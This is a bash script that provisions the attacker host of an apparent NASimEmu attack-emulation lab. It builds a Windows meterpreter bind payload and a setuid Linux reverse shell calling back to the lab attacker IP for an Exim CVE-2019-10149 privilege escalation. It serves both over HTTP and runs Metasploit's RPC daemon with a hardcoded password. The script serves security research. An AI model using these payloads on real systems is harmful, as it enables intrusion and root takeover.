#!/bin/bash

echo "Bootstrapping attacker"
sudo systemctl stop NetworkManager.service

# The lab has no internet between subnets, so the payloads pulled onto the
# targets are generated once here and served from the attacker instead of a
# public URL.
PAYLOAD_DIR=/opt/payloads
mkdir -p "$PAYLOAD_DIR"

# Windows meterpreter payload the wp_ninja exploit pulls onto the target
# (bind_tcp on 4444, matching exploit_wp_ninja).
msfvenom -p windows/meterpreter/bind_tcp LPORT=4444 -f exe -o "$PAYLOAD_DIR/windows_bind_meterpreter_4444.exe"

# x64 reverse shell for the Exim CVE-2019-10149 privesc. The emulation wrapper
# downloads this to the target, SMTP-injects ${run{}} to make it SUID root,
# then executes it -- it connects back to a multi/handler on the attacker
# (see privesc_exim_deliver_message). LHOST is hardcoded to the lab's attacker
# IP; LPORT 8183 avoids collisions with the apport (8181) and windscribe (8182)
# reverse handlers.
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.0.100 LPORT=8183 PrependSetuid=true PrependSetgid=true -f elf -o "$PAYLOAD_DIR/linux_x64_reverse_shell_8183.elf"

# --- Reboot-persistent services via systemd --------------------------------
# msfrpcd and the payload HTTP server used to be started inline and persisted
# with @reboot cron. Cron did not reliably survive a halt/up cycle and gives no
# crash supervision, so they run as supervised systemd units (Restart=always)
# instead. msfrpcd runs in the foreground (-f) so systemd can supervise it.
cat > /etc/systemd/system/nasim-msfrpcd.service <<'UNIT'
[Unit]
Description=NASimEmu Metasploit RPC daemon
After=network.target

[Service]
Type=simple
User=vagrant
ExecStart=/usr/bin/msfrpcd -P msfpassword -f
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT

cat > /etc/systemd/system/nasim-payload-http.service <<'UNIT'
[Unit]
Description=NASimEmu payload HTTP server
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 -m http.server 8000 --bind 0.0.0.0 --directory /opt/payloads
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT

# Inter-subnet routes are persisted separately by setup-network.py, which
# installs an /etc/network/if-up.d hook so they are re-added on every `ifup
# eth1` (a boot-time service cannot win: `vagrant up` re-applies the eth1 stanza
# afterwards and flushes manually-added routes).

systemctl daemon-reload
systemctl enable --now nasim-msfrpcd.service nasim-payload-http.service

sudo apt update
sudo apt install -y lynx # lynx is a useful tool for debugging http servers
# Idempotent: only append these convenience settings if not already present, so
# re-provisioning does not pile up duplicate lines.
grep -q "accept_all_cookies=on" /home/vagrant/.lynxrc 2>/dev/null || echo "accept_all_cookies=on" >> /home/vagrant/.lynxrc

# partial search in console...
if ! grep -q 'up-line-or-beginning-search' ~/.zshrc 2>/dev/null; then
cat >> ~/.zshrc <<'ZRC'
autoload -U up-line-or-beginning-search
autoload -U down-line-or-beginning-search
zle -N up-line-or-beginning-search
zle -N down-line-or-beginning-search
bindkey "$key[Up]" up-line-or-beginning-search
bindkey "$key[Down]" down-line-or-beginning-search
ZRC
fi
